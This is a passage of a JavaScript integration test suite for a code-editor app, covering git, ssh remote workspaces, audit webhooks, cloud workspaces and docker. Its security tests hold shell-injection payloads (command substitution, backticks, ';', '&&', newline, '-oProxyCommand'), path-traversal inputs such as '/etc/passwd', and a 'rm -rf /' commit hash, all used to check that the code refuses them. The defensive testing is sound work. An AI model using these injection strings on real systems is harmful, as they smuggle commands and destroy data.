      const rd = await ghMod.gitDiffFile(R, 'moved.txt', 'staged', 'new.txt')
      if (rd.error || rd.binary) throw new Error('rename diff: ' + JSON.stringify(rd))
      x(`git -C "${R}" commit -qm mv`, q)

      // --- unusual filenames (spaces, quote, unicode, leading dash) round-trip through stage + diff ---
      const odd = ['sp ace.txt', 'quo"te.txt', 'ünï cødé.txt', '-dash.txt']
      for (const f of odd) fs.writeFileSync(path.join(R, f), f + '\n')
      const os1 = await ghMod.gitSnapshot(R)
      for (const f of odd) if (!os1.changes.some((c) => c.file === f && c.x === '?')) throw new Error('unusual name not listed verbatim: ' + f + ' in ' + JSON.stringify(os1.changes.map((c) => c.file)))
      const stg = await ghMod.gitStage(R, odd)
      if (!stg.ok) throw new Error('staging unusual names: ' + stg.error)
      const os2 = await ghMod.gitSnapshot(R)
      for (const f of odd) if (!os2.changes.some((c) => c.file === f && c.x === 'A')) throw new Error('unusual name not staged: ' + f)
      const dd = await ghMod.gitDiffFile(R, '-dash.txt', 'staged')
      if (dd.error || dd.added !== 1) throw new Error('a dash-named file must diff as a file, not a flag: ' + JSON.stringify(dd))
      x(`git -C "${R}" commit -qm odd`, q)

      // --- security: the diff channel refuses traversal and absolute paths ---
      for (const bad of ['../x', '/etc/passwd', 'a\nb']) {
        const r1 = await ghMod.gitDiffFile(R, bad, 'unstaged')
        const r2 = await ghMod.gitDiffFile(R, bad, 'untracked')
        if (!r1.error || !r2.error) throw new Error('unsafe path accepted by gitDiffFile: ' + JSON.stringify(bad))
      }

      // --- 1,000 changed files: still one process, and an exact total ---
      const many = path.join(R, 'many')
      fs.mkdirSync(many)
      for (let i = 0; i < 1000; i++) fs.writeFileSync(path.join(many, `f${i}.txt`), `${i}\n`)
      const t0 = Date.now()
      const [big, bProc] = await counted(() => ghMod.gitSnapshot(R))
      const bigMs = Date.now() - t0
      if (big.total !== 1000 || big.changes.length !== 1000 || big.truncated) throw new Error(`1000 files: total=${big.total} rows=${big.changes.length} truncated=${big.truncated}`)
      if (bProc !== 1) throw new Error(`1000 files cost ${bProc} processes`)
      notes.push(`1000files=${bigMs}ms/${bProc}p`)
      // Legacy gitInfo is now a projection: no extra processes beyond the snapshot's.
      const [info, infoProc] = await counted(() => ghMod.gitInfo(R))
      if (info.changes.length !== 1000 || info.branch !== 'main' || infoProc > 3) throw new Error(`gitInfo: ${info.changes.length} rows, ${infoProc} processes`)
      fs.rmSync(many, { recursive: true, force: true })

      // --- a subfolder project: scoped rows, stripped paths, outside-staged counted, watcher target ---
      fs.mkdirSync(path.join(R, 'sub', 'deep'), { recursive: true })
      fs.writeFileSync(path.join(R, 'sub', 'deep', 'in.txt'), 'in\n')
      fs.writeFileSync(path.join(R, 'out.txt'), 'out\n')
      x(`git -C "${R}" add out.txt`, q)
      const [subSnap, sProc] = await counted(() => ghMod.gitSnapshot(path.join(R, 'sub')))
      if (subSnap.isRepoRoot || subSnap.changes.map((c) => c.file).join() !== 'deep/in.txt') throw new Error('subfolder rows: ' + JSON.stringify(subSnap.changes))
      if (subSnap.outsideStaged !== 1) throw new Error('a staged file outside the folder must be counted for the commit: ' + subSnap.outsideStaged)
      if (sProc !== 1) throw new Error(`subfolder snapshot cost ${sProc}`)
      const loc = ghMod.findRepo(path.join(R, 'sub', 'deep'))
      if (!loc || loc.prefix !== 'sub/deep/' || path.resolve(loc.root) !== path.resolve(R)) throw new Error('findRepo: ' + JSON.stringify(loc))
      x(`git -C "${R}" reset -q out.txt && rm -rf "${R}/sub" "${R}/out.txt"`, q)

      // --- upstream + ahead/behind, publish, detached ---
      x(`git init -q --bare "${O}" && git -C "${R}" remote add origin "${O}"`, q)
      const noUp = await ghMod.gitSnapshot(R)
      if (noUp.upstream !== null) throw new Error('remote without upstream must still read no-upstream')
      const remotes1 = await ghMod.gitRemotesCached(R)
      if (remotes1.length !== 1 || remotes1[0].name !== 'origin') throw new Error('remotes')
      x(`git -C "${R}" push -qu origin main`, q)
      fs.writeFileSync(path.join(R, 'ahead.txt'), 'x\n')
      x(`git -C "${R}" add -A && git -C "${R}" commit -qm ahead`, q)
      const up = await ghMod.gitSnapshot(R)
      if (up.upstream !== 'origin/main' || up.ahead !== 1 || up.behind !== 0) throw new Error('ahead/behind from the status header: ' + JSON.stringify({ u: up.upstream, a: up.ahead, b: up.behind }))
      x(`git -C "${R}" checkout -q --detach`, q)
      const det = await ghMod.gitSnapshot(R)
      if (!det.detached || det.branch !== '') throw new Error('detached: ' + JSON.stringify({ d: det.detached, b: det.branch }))
      x(`git -C "${R}" checkout -q main`, q)

      // --- cold caches: served from memory until the files git rewrites actually change ---
      const [b1, b1p] = await counted(() => ghMod.gitBranchesCached(R))
      const [b2, b2p] = await counted(() => ghMod.gitBranchesCached(R))
      if (b1p < 1 || b2p !== 0 || b2 !== b1) throw new Error(`branch cache: first=${b1p} second=${b2p}`)
      x(`git -C "${R}" branch feature/cached`, q)
      const [b3, b3p] = await counted(() => ghMod.gitBranchesCached(R))
      if (b3p < 1 || !b3.some((b) => b.name === 'feature/cached')) throw new Error('branch cache did not invalidate after `git branch`')
      const [t1, t1p] = await counted(() => ghMod.gitTimelineCached(R))
      const [, t2p] = await counted(() => ghMod.gitTimelineCached(R))
      if (t1p < 1 || t2p !== 0) throw new Error(`timeline cache: ${t1p}/${t2p}`)
      fs.writeFileSync(path.join(R, 'tl.txt'), 'y\n')
      x(`git -C "${R}" add -A && git -C "${R}" commit -qm tl`, q)
      const [t3] = await counted(() => ghMod.gitTimelineCached(R))
      if (t3.length !== t1.length + 1 || t3[0].subject !== 'tl') throw new Error('timeline cache stale after a commit')
      // `push -u` wrote branch.main.remote into .git/config, so the first read after it is an
      // honest miss; the SECOND is what must be served from memory.
      await ghMod.gitRemotesCached(R)
      const [, r2p] = await counted(() => ghMod.gitRemotesCached(R))
      if (r2p !== 0) throw new Error('remotes cache miss with an unchanged config')
      x(`git -C "${R}" remote add mirror "${O}"`, q)
      const [r3] = await counted(() => ghMod.gitRemotesCached(R))
      if (r3.length !== 2) throw new Error('remotes cache stale after `remote add`')

      // --- merge conflict: reported by the same one process, and the diff channel counts hunks ---
      fs.writeFileSync(path.join(R, 'conf.txt'), 'base\n')
      x(`git -C "${R}" add -A && git -C "${R}" commit -qm base && git -C "${R}" checkout -q -b theirs`, q)
      fs.writeFileSync(path.join(R, 'conf.txt'), 'theirs\n')
      x(`git -C "${R}" commit -qam theirs && git -C "${R}" checkout -q main`, q)
      fs.writeFileSync(path.join(R, 'conf.txt'), 'ours\n')
      x(`git -C "${R}" commit -qam ours`, q)
      await ghMod.gitMerge(R, 'theirs')
      const [cf, cfProc] = await counted(() => ghMod.gitSnapshot(R))
      if (!cf.merging || !cf.conflicts.includes('conf.txt') || cfProc !== 1) throw new Error('conflict snapshot: ' + JSON.stringify({ m: cf.merging, c: cf.conflicts, p: cfProc }))
      const cd = await ghMod.gitDiffFile(R, 'conf.txt', 'conflict')
      if (cd.conflictHunks !== 1) throw new Error('conflict hunk count: ' + JSON.stringify(cd))
      await ghMod.gitMergeAbort(R)
      if ((await ghMod.gitSnapshot(R)).merging) throw new Error('merging flag stale after abort')
      return notes.join(' · ') + ' · MM diffs exact · rename/orig · odd names · 1000 files exact · subfolder scoped · upstream/detached · caches invalidate on real changes · conflict'
    } finally {
      fs.rmSync(root, { recursive: true, force: true })
    }
  })

  // ---------- Enterprise: company server via fake ssh (full chain, no server) ----------
  const remoteMod = require(path.join(WORKDIR, 'main', 'remote.js'))
  const auditMod = require(path.join(WORKDIR, 'main', 'audit.js'))
  const aiMod = require(path.join(WORKDIR, 'main', 'ai-edit.js'))
  const SERVER_DIR = path.join(WORKDIR, 'server')
  const FAKE_SSH = path.join(WORKDIR, 'fake-ssh.sh')

  await step('binOverride gate: packaged build ignores STUDIO_*_BIN; unpackaged honors it', async () => {
    const { binOverride, pickBin } = require(path.join(WORKDIR, 'main', 'util.js'))
    // Pure gate (deterministic, no Electron mock): packaged → fallback; unpackaged → env||fallback.
    if (pickBin(true, '/tmp/fake', 'docker') !== 'docker') throw new Error('packaged must ignore the env override')
    if (pickBin(false, '/tmp/fake', 'docker') !== '/tmp/fake') throw new Error('unpackaged must honor the env override')
    if (pickBin(false, undefined, 'docker') !== 'docker') throw new Error('unset env → fallback')
    if (pickBin(false, '', 'docker') !== 'docker') throw new Error('empty env → fallback')
    // Live wiring: the test harness runs UNPACKAGED, so binOverride honors a set env var
    // (this is exactly why every STUDIO_*_BIN fake below keeps working).
    const prev = process.env.STUDIO_BIN_PROBE
    process.env.STUDIO_BIN_PROBE = '/tmp/probe-bin'
    try {
      if (binOverride('STUDIO_BIN_PROBE', 'realbin') !== '/tmp/probe-bin') throw new Error('unpackaged harness should honor env')
      if (binOverride('STUDIO_BIN_UNSET_XYZ', 'realbin') !== 'realbin') throw new Error('unset → fallback')
    } finally {
      if (prev === undefined) delete process.env.STUDIO_BIN_PROBE
      else process.env.STUDIO_BIN_PROBE = prev
    }
    return 'packaged→fallback (un-spoofable); unpackaged honors env; empty/unset→fallback'
  })

  await step('ssh: every hostile host/user/port/key/command survives as ONE argv element', async () => {
    /**
     * THE BUG THIS LOCKS DOWN. `sshBase()` used to build a command STRING and hand it to a shell:
     *
     *   `${SSH()} -i ${JSON.stringify(cfg.keyPath)} -p ${port} … ${JSON.stringify(`${user}@${host}`)}`
     *
     * `JSON.stringify` emits double quotes, and a POSIX shell expands `$(...)`, backticks and `$VAR`
     * inside those. Host, user, key path and remote command all arrive from a settings form, a
     * config file or a control-plane response, so every one of them executed. Two assertions here,
     * and both are needed: the argv SHAPE (nothing concatenated, `--` before the destination) and a
     * LIVE run proving the payloads reached the child intact and nothing ran.
     */
    const RECORD = path.join(WORKDIR, 'ssh-argv.txt')
    const TRIP = path.join(WORKDIR, 'ssh-pwned')
    const REC = path.join(WORKDIR, 'ssh-recorder.js')
    // A NODE recorder, writing JSON. A line-per-argument shell recorder cannot represent a payload
    // that CONTAINS a newline — and "a newline in the host" is one of the cases under test, so the
    // recording format was hiding the very thing it was meant to prove.
    fs.writeFileSync(
      REC,
      `#!/usr/bin/env node\nrequire('node:fs').writeFileSync(${JSON.stringify(RECORD)}, JSON.stringify(process.argv.slice(2)))\n`
    )
    fs.chmodSync(REC, 0o755)

    const payloads = [
      `h$(touch ${TRIP})`,
      'h`touch ' + TRIP + '`',
      `h;touch ${TRIP}`,
      `h\ntouch ${TRIP}`,
      `h && touch ${TRIP}`,
      '-oProxyCommand=touch ' + TRIP
    ]

    const prevBin = process.env.STUDIO_SSH_BIN
    process.env.STUDIO_SSH_BIN = REC
    try {
      for (const host of payloads) {
        const cfg = { host, user: `u;touch ${TRIP}`, port: 22, keyPath: `/k ey/$(touch ${TRIP})`, root: '/r' }
        const cmd = `sh -c 'echo $(touch ${TRIP})'`

        // --- shape ---
        const args = remoteMod.sshArgs(cfg, [], cmd)
        const dest = `${cfg.user}@${cfg.host}`
        if (!args.includes(dest)) throw new Error(`destination was not one element: ${JSON.stringify(args)}`)
        if (!args.includes(cfg.keyPath)) throw new Error('key path was not one element')
        if (!args.includes(cmd)) throw new Error('remote command was not one element')
        // `--` must come BEFORE the destination, or ssh's OWN option parser reads a host beginning
        // with '-' as a flag. An argv array stops the shell; only `--` stops ssh.
        const dd = args.indexOf('--')
        if (dd === -1 || dd > args.indexOf(dest)) throw new Error(`no end-of-options before the destination: ${JSON.stringify(args)}`)
        // Nothing may have been glued together into a mini command line.
        if (args.some((a) => /\s-o\s|\s-i\s|\s-p\s/.test(a))) throw new Error(`argv element looks concatenated: ${JSON.stringify(args)}`)

        // --- live ---
        fs.rmSync(RECORD, { force: true })
        await remoteMod.sshRun(cfg, cmd)
        const got = JSON.parse(fs.readFileSync(RECORD, 'utf8'))
        if (!got.includes(dest)) throw new Error(`the child did not receive the destination verbatim: ${JSON.stringify(got)}`)
        if (!got.includes(cmd)) throw new Error('the child did not receive the command verbatim')
        if (fs.existsSync(TRIP)) throw new Error(`a payload EXECUTED for host ${JSON.stringify(host)} — a shell parsed it`)
      }
    } finally {
      if (prevBin === undefined) delete process.env.STUDIO_SSH_BIN
      else process.env.STUDIO_SSH_BIN = prevBin
    }
    return `${payloads.length} injection payloads (\$(), backticks, ;, newline, &&, -o option injection) reached ssh as literal argv; none executed`
  })

  await step('company server: connect/list/read/write over (fake) ssh', async () => {
    fs.mkdirSync(path.join(SERVER_DIR, 'src'), { recursive: true })
    fs.mkdirSync(path.join(SERVER_DIR, 'node_modules'), { recursive: true })
    fs.writeFileSync(path.join(SERVER_DIR, 'src', 'app.py'), 'print("company")\n')
    // Fake ssh: ignore every flag, execute the final argument (the remote command) locally.
    fs.writeFileSync(FAKE_SSH, '#!/bin/sh\n# -N = tunnel mode: just stay alive (tests kill us)\ncase " $* " in *" -N "*) exec sleep 30;; esac\nfor last; do :; done\nexec sh -c "$last"\n')
    fs.chmodSync(FAKE_SSH, 0o755)
    process.env.STUDIO_SSH_BIN = FAKE_SSH

    const cfg = { host: 'aws.example', user: 'deploy', port: 22, keyPath: '', root: SERVER_DIR }
    const policy = { confidential: true, allowExport: false, allowedProviders: ['mock'], fraudWebhook: undefined }

    const bad = await remoteMod.remoteConnect({ ...cfg, root: '/no/such/dir/xyz' }, policy)
    if (bad.ok) throw new Error('connected to a missing root')

    const ok = await remoteMod.remoteConnect(cfg, policy)
    if (!ok.ok) throw new Error(ok.error)

    const list = await remoteMod.remoteList(SERVER_DIR)
    if (!list.some((e) => e.name === 'src' && e.isDir)) throw new Error(JSON.stringify(list))
    if (list.some((e) => e.name === 'node_modules')) throw new Error('node_modules not hidden')

    const read = await remoteMod.remoteRead(`${SERVER_DIR}/src/app.py`)
    if (!read.ok || !read.content.includes('company')) throw new Error(JSON.stringify(read))

    const write = await remoteMod.remoteWrite(`${SERVER_DIR}/src/app.py`, 'print("edited from studio")\n')
    if (!write.ok) throw new Error(write.error)
    if (!fs.readFileSync(path.join(SERVER_DIR, 'src', 'app.py'), 'utf8').includes('edited from studio'))
      throw new Error('remote write did not land')

    const escape = await remoteMod.remoteRead('/etc/hosts')
    if (escape.ok) throw new Error('read outside the workspace root was allowed')

    const exec = await remoteMod.remoteExec('ls src')
    if (!exec.ok || !exec.output.includes('app.py')) throw new Error(JSON.stringify(exec))
    return 'connect ✓ list ✓ read ✓ write ✓ root-confined ✓ exec ✓'
  })

  await step('confidential mode: server code blocked from non-approved AI, audited', async () => {
    const blocked = await aiMod.editSelection({
      projectPath: '/', file: 'ssh://x/app.py', fileContent: 'a', startLine: 1, endLine: 1,
      selectedText: 'a', instruction: 'change it', provider: 'groq'
    })
    if (blocked.ok || !(blocked.error || '').includes('policy')) throw new Error(JSON.stringify(blocked))
    writeScript(['ok_replacement'])
    const allowed = await aiMod.editSelection({
      projectPath: '/', file: 'ssh://x/app.py', fileContent: 'a', startLine: 1, endLine: 1,
      selectedText: 'a', instruction: 'change it', provider: 'mock'
    })
    if (!allowed.ok) throw new Error(allowed.error)
    const tailLog = auditMod.auditTail()
    if (!tailLog.some((e) => e.event === 'ai-blocked')) throw new Error('ai-blocked not audited')
    if (!tailLog.some((e) => e.event === 'remote-save')) throw new Error('remote-save not audited')
    return 'groq blocked + audited; approved provider allowed'
  })

  await step('fraud report POSTs the audit tail to the company webhook', async () => {
    const http = require('node:http')
    let received = null
    const srv = http.createServer((req, res) => {
      let body = ''
      req.on('data', (c) => (body += c))
      req.on('end', () => {
        received = JSON.parse(body)
        res.writeHead(200).end('ok')
      })
    })
    await new Promise((r) => srv.listen(0, '127.0.0.1', r))
    const url = `http://127.0.0.1:${srv.address().port}/fraud`
    const res = await auditMod.reportFraud(url, 'test violation')
    srv.close()
    if (!res.ok || !res.delivered) throw new Error(JSON.stringify(res))
    if (!received || received.reason !== 'test violation' || !Array.isArray(received.recentAudit))
      throw new Error('webhook body malformed')
    if (!received.recentAudit.some((e) => e.event === 'fraud-report')) throw new Error('audit tail missing')
    remoteMod.remoteDisconnect()
    return `delivered with ${received.recentAudit.length} audit entries`
  })

  // ---------- ATOMIC Workspaces ----------
  const wsMod = require(path.join(WORKDIR, 'main', 'workspaces.js'))
  const keyvault = require(path.join(WORKDIR, 'main', 'keyvault.js'))
  const WS_ROOT = path.join(WORKDIR, 'ws-company')

  await step('workspaces: company provisioning (template, non-empty guard, registry)', async () => {
    const cfg = { host: 'byo.fake', user: 'deploy', port: 22, keyPath: '', root: WS_ROOT }
    const policy = { confidential: true, allowExport: false, allowedProviders: ['mock'] }

    const created = await wsMod.wsCreateCompany({ name: 'pharmacy-site', cfg, policy, template: 'static-html' })
    if (!created.ok) throw new Error(created.error)
    if (!fs.existsSync(path.join(WS_ROOT, 'index.html'))) throw new Error('template index.html missing on the "server"')
    if (!fs.existsSync(path.join(WS_ROOT, 'workspace.json'))) throw new Error('workspace.json missing')

    const again = await wsMod.wsCreateCompany({ name: 'clobber', cfg, policy })
    if (again.ok) throw new Error('non-empty root was NOT refused')

    const list = wsMod.wsList()
    if (!list.some((w) => w.name === 'pharmacy-site' && w.kind === 'company')) throw new Error(JSON.stringify(list))
    return `provisioned + guarded + registered (${created.workspace.id})`
  })

  await step('workspaces: open → health + connect + manifest', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'pharmacy-site')
    const res = await wsMod.wsOpen(w.id)
    if (!res.ok) throw new Error(res.error)
    if (!res.health?.ssh) throw new Error('health probe failed')
    if (res.manifest?.framework !== 'static-html') throw new Error(`manifest = ${JSON.stringify(res.manifest)}`)
    if (!wsMod.wsGet(w.id).lastOpened) throw new Error('lastOpened not stamped')
    return `health os=${res.health.os} cpus=${res.health.cpus} · manifest ${res.manifest.framework}`
  })

  await step('workspaces: secrets stored in keychain, injected into exec env', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'pharmacy-site')
    wsMod.wsSecretsSet(w.id, { MY_API_KEY: 's3cr3t-value!$x', DB_URL: 'postgres://u:p@h/db' })
    const names = wsMod.wsSecretNames(w.id)
    if (JSON.stringify(names) !== JSON.stringify(['DB_URL', 'MY_API_KEY'])) throw new Error(JSON.stringify(names))
    const reg = fs.readFileSync(path.join(app.getPath('userData'), 'workspaces.json'), 'utf8')
    if (reg.includes('s3cr3t')) throw new Error('SECRET LEAKED into the registry file')
    const res = await wsMod.wsExec(w.id, 'env | grep MY_API_KEY')
    if (!res.output.includes('s3cr3t-value!$x')) throw new Error(`secret not injected: ${res.output.slice(0, 120)}`)
    return 'names listable, values keychain-only, injected at runtime'
  })

  await step('workspaces: company snapshot → modify → restore', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'pharmacy-site')
    const snap = await wsMod.wsSnapshot(w.id, 'before-change', 'test snapshot')
    if (!snap.ok) throw new Error(snap.error)
    fs.writeFileSync(path.join(WS_ROOT, 'index.html'), 'RUINED')
    const snaps = await wsMod.wsSnapshots(w.id)
    if (!snaps.length || snaps[0].name !== 'before-change') {
      const sdir = path.join(WS_ROOT, '.studio-snapshots')
      const onDisk = fs.existsSync(sdir) ? fs.readdirSync(sdir) : 'NO_DIR'
      throw new Error(`snaps=${JSON.stringify(snaps)} onDisk=${JSON.stringify(onDisk)}`)
    }
    const rest = await wsMod.wsRestore(w.id, snaps[0].id)
    if (!rest.ok) throw new Error(rest.error)
    if (!fs.readFileSync(path.join(WS_ROOT, 'index.html'), 'utf8').includes('workspace is ready'))
      throw new Error('restore did not bring the file back')
    return `snapshot ${snaps[0].id} taken, file ruined, restored`
  })

  await step('workspaces: delete removes from registry, never the server files', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'pharmacy-site')
    const del = await wsMod.wsDelete(w.id, false)
    if (!del.ok) throw new Error(del.error)
    if (wsMod.wsList().some((x) => x.id === w.id)) throw new Error('still in registry')
    if (!fs.existsSync(path.join(WS_ROOT, 'index.html'))) throw new Error('server files were deleted!')
    remoteMod.remoteDisconnect()
    return 'forgotten locally, server untouched'
  })

  // ---------- ATOMIC Cloud against the REAL reference server ----------
  const { spawn } = require('node:child_process')
  const CLOUD_ROOT = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-cloud-'))
  const CLOUD_TOKEN = 'test-token-123'
  let cloudProc = null
  let cloudUrl = ''

  await step('cloud: reference server boots (ephemeral port) and rejects bad tokens', async () => {
    cloudProc = spawn(process.execPath, [path.join(REPO, 'server', 'atomic-workspaced.mjs')], {
      env: {
        ...process.env,
        ELECTRON_RUN_AS_NODE: '1',
        ATOMIC_WS_TOKEN: CLOUD_TOKEN,
        ATOMIC_WS_ROOT: CLOUD_ROOT,
        ATOMIC_WS_PORT: '0',
        ATOMIC_WS_IDLE_MS: '400',
        ATOMIC_WS_SWEEP_MS: '150'
      }
    })
    const port = await new Promise((resolve, reject) => {
      const to = setTimeout(() => reject(new Error('server did not boot')), 8000)
      cloudProc.stdout.on('data', (d) => {
        const m = String(d).match(/listening on [\d.]+:(\d+)/)
        if (m) {
          clearTimeout(to)
          resolve(m[1])
        }
      })
      cloudProc.stderr.on('data', (d) => console.error('  [server-err]', String(d).trim()))
      cloudProc.on('exit', (c, sig) => console.error('  [server exited]', c, sig))
    })
    cloudUrl = `http://127.0.0.1:${port}`
    const bad = await fetch(`${cloudUrl}/v1/workspaces`, { headers: { Authorization: 'Bearer wrong' } })
    if (bad.status !== 401) throw new Error(`bad token → ${bad.status}`)
    const none = await fetch(`${cloudUrl}/v1/workspaces`)
    if (none.status !== 401) throw new Error(`no token → ${none.status}`)
    return `${cloudUrl} · 401 on bad/missing token`
  })

  await step('cloud: create workspace → dir + template + ssh coordinates', async () => {
    wsMod.wsCloudSetup(cloudUrl)
    keyvault.setApiKey('atomic-cloud', CLOUD_TOKEN)
    const res = await wsMod.wsCreateCloud({ name: 'demo-shop', template: 'static-html' })
    if (!res.ok) throw new Error(res.error)
    const w = res.workspace
    if (w.kind !== 'cloud' || !w.cfg.root.includes(CLOUD_ROOT)) throw new Error(JSON.stringify(w.cfg))
    if (!fs.existsSync(path.join(w.cfg.root, 'index.html'))) throw new Error('cloud template missing')
    return `created ${w.id} at ${w.cfg.root}`
  })

  await step('cloud: idle auto-suspend, busy hold, auto-wake on open', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'demo-shop')
    // Idle out (idle=400ms, sweep=150ms).
    await new Promise((r) => setTimeout(r, 900))
    const auth = { headers: { Authorization: `Bearer ${CLOUD_TOKEN}` } }
    let state = (await (await fetch(`${cloudUrl}/v1/workspaces/${w.id}`, auth)).json()).state
    if (state !== 'suspended') throw new Error(`expected suspended, got ${state}`)

    // wsOpen must auto-wake it (fake ssh makes the data plane work).
    const open = await wsMod.wsOpen(w.id)
    if (!open.ok) throw new Error(open.error)
    if (!open.woke) throw new Error('auto-wake not reported')

    // Busy keepalive holds off the idle sweep.
    await fetch(`${cloudUrl}/v1/workspaces/${w.id}/keepalive`, { ...auth, method: 'POST', headers: { ...auth.headers, 'Content-Type': 'application/json' }, body: JSON.stringify({ busy: true }) })
    await new Promise((r) => setTimeout(r, 900))
    state = (await (await fetch(`${cloudUrl}/v1/workspaces/${w.id}`, auth)).json()).state
    if (state !== 'ready') throw new Error(`busy hold failed — state ${state}`)
    remoteMod.remoteDisconnect()
    wsMod.stopKeepalive()
    return 'suspended when idle · woke on open · busy signal holds suspend'
  })

  await step('cloud: snapshots + restore via the control plane', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'demo-shop')
    const snap = await wsMod.wsSnapshot(w.id, 'v1', 'first version')
    if (!snap.ok) throw new Error(snap.error)
    fs.writeFileSync(path.join(w.cfg.root, 'index.html'), 'BROKEN')
    const snaps = await wsMod.wsSnapshots(w.id)
    if (!snaps.length || snaps[0].name !== 'v1') throw new Error(JSON.stringify(snaps))
    const rest = await wsMod.wsRestore(w.id, snaps[0].id)
    if (!rest.ok) throw new Error(rest.error)
    if (!fs.readFileSync(path.join(w.cfg.root, 'index.html'), 'utf8').includes('cloud workspace is ready'))
      throw new Error('cloud restore failed')
    return `snapshot ${snaps[0].id} (${snaps[0].bytes} bytes) → restore ok`
  })

  await step('cloud: delete moves the workspace to trash (7-day recovery)', async () => {
    const w = wsMod.wsList().find((x) => x.name === 'demo-shop')
    const del = await wsMod.wsDelete(w.id, true)
    if (!del.ok) throw new Error(del.error)
    if (fs.existsSync(w.cfg.root)) throw new Error('workspace dir still live')
    const trash = fs.readdirSync(path.join(CLOUD_ROOT, '.trash'))
    if (!trash.some((t) => t.startsWith(w.id))) throw new Error(`not in trash: ${trash}`)
    cloudProc?.kill()
    return `trashed as ${trash[0]}`
  })


  // ---------- Phase 1: timeline, index v2, agent queue, tunnels ----------
  await step('git timeline: commits parsed with author/time/subject + per-commit files', async () => {
    const tl = await ghMod.gitTimeline(REPO_DIR)
    if (tl.length < 2) throw new Error(`only ${tl.length} commits`)
    if (!tl.some((c) => c.subject === 'add feature')) throw new Error(JSON.stringify(tl))
    if (!tl[0].hash || !tl[0].author || !tl[0].ts) throw new Error('missing fields')
    const files = await ghMod.gitCommitFiles(REPO_DIR, tl.find((c) => c.subject === 'add feature').hash)
    if (!files.some((f) => f.includes('feature.js'))) throw new Error(JSON.stringify(files))
    const evil = await ghMod.gitCommitFiles(REPO_DIR, 'x; rm -rf /')
    if (evil.length) throw new Error('bad hash accepted')
    return `${tl.length} commits · files for "add feature": ${files[0]}`
  })

  const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
  await step('AI index v2: background cache + imports + refresh + search-everywhere', async () => {
    fs.writeFileSync(path.join(PROJ, 'src/imp.js'), "const u = require('./util')\nmodule.exports = u\n")
    const idx = indexMod.buildProjectIndex(PROJ)
    if (!idx.files.some((f) => f.path === 'src/app.js' && f.symbols.some((s) => s.name === 'greet')))
      throw new Error('symbols missing')
    if (!idx.files.some((f) => f.path === 'src/imp.js' && f.imports.includes('./util')))
      throw new Error('imports missing')
    // Disk cache exists and is readable back.
    const cached = indexMod.getProjectIndex(PROJ)
    if (cached.builtAt !== idx.builtAt) throw new Error('memory cache miss')
    // Save-time refresh picks up a new symbol.
    fs.writeFileSync(path.join(PROJ, 'src/imp.js'), "const u = require('./util')\nfunction freshSymbol() {}\nmodule.exports = u\n")
    indexMod.refreshIndexedFile(PROJ, 'src/imp.js')
    const hits = indexMod.indexSearch(PROJ, 'freshsymbol')
    if (!hits.some((h) => h.kind === 'symbol' && h.path === 'src/imp.js')) throw new Error(JSON.stringify(hits))
    const impHits = indexMod.indexSearch(PROJ, './util')
    if (!impHits.some((h) => h.kind === 'import')) throw new Error('import search failed')
    return `indexed ${idx.files.length} files · refresh + symbol/import search ok`
  })

  await step('background agents: second instruction queues, then auto-runs', async () => {
    agent.resetSession()
    events.length = 0
    writeScript(['ACTION done\nRun A finished.', 'ACTION done\nRun B finished.'])
    const a = agent.startAgent({ projectPath: PROJ, instruction: 'task A', mode: 'plan', provider: 'mock', newChat: true }, emit)
    const b = await agent.startAgent({ projectPath: PROJ, instruction: 'task B', mode: 'plan', provider: 'mock' }, emit)
    if (!b.queued) throw new Error('second run was not queued')
    await a
    await new Promise((r) => setTimeout(r, 400)) // let the queued run drain
    const done = byType('done')
    if (done.length !== 2) throw new Error(`done events: ${done.length}`)
    if (byType('queued').length !== 1 || byType('started').length !== 2) throw new Error('event shape wrong')
    if (agent.getAgentState().queued !== 0) throw new Error('queue not drained')
    return 'queued at position 1 → auto-ran → both done'
  })

  await step('port forwarding: ssh -N tunnel opens, lists, closes', async () => {
    const cfg = { host: 'byo.fake', user: 'deploy', port: 22, keyPath: '', root: SERVER_DIR }
    const policy = { confidential: false, allowExport: true, allowedProviders: [] }
    const conn = await remoteMod.remoteConnect(cfg, policy)
    if (!conn.ok) throw new Error(conn.error)
    const t = await remoteMod.tunnelOpen(9313)
    if (!t.ok) throw new Error(t.error)
    if (remoteMod.tunnelList().length !== 1) throw new Error('tunnel not listed')
    remoteMod.tunnelClose(t.tunnel.id)
    if (remoteMod.tunnelList().length !== 0) throw new Error('tunnel not closed')
    const bad = await remoteMod.tunnelOpen(99999)
    if (bad.ok) throw new Error('invalid port accepted')
    remoteMod.remoteDisconnect()
    return `tunnel ${t.tunnel.localPort}←:9313 opened, listed, closed · invalid port refused`
  })

  // ---------- Phase 2: docker integration ----------
  await step('docker: compose detect + lifecycle via the CLI (fake bin), graceful when absent', async () => {
    const dockerMod = require(path.join(WORKDIR, 'main', 'docker.js'))
    const dproj = path.join(WORKDIR, 'dockerproj')
    fs.mkdirSync(dproj, { recursive: true })
    if (dockerMod.composeFile(dproj)) throw new Error('compose detected in empty dir')
    fs.writeFileSync(path.join(dproj, 'docker-compose.yml'), 'services:\n  web:\n    image: nginx\n')
    if (dockerMod.composeFile(dproj) !== 'docker-compose.yml') throw new Error('compose not detected')

    // Fake docker CLI records its argv.
    const fakeDocker = path.join(WORKDIR, 'fake-docker.sh')
    const argsLog = path.join(WORKDIR, 'docker-args.txt')
    fs.writeFileSync(fakeDocker, `#!/bin/sh\necho "$@" >> ${JSON.stringify(argsLog)}\necho FAKE_DOCKER_OK\n`)
    fs.chmodSync(fakeDocker, 0o755)
    process.env.STUDIO_DOCKER_BIN = fakeDocker

    const lines = []
    const up = await dockerMod.composeRun(dproj, 'up', (l) => lines.push(l.text))
    if (!up.ok || !up.output.includes('FAKE_DOCKER_OK')) throw new Error(JSON.stringify(up))
    const logged = fs.readFileSync(argsLog, 'utf8')
    if (!logged.includes('compose up -d')) throw new Error(`argv: ${logged}`)
    if (!lines.some((t) => t.includes('FAKE_DOCKER_OK'))) throw new Error('output not streamed')

    // Graceful degradation when docker is missing entirely.
    process.env.STUDIO_DOCKER_BIN = path.join(WORKDIR, 'no-such-docker')
    const missing = await dockerMod.composeRun(dproj, 'ps', () => {})
    if (missing.ok || !missing.output.toLowerCase().includes('not installed')) throw new Error(JSON.stringify(missing))
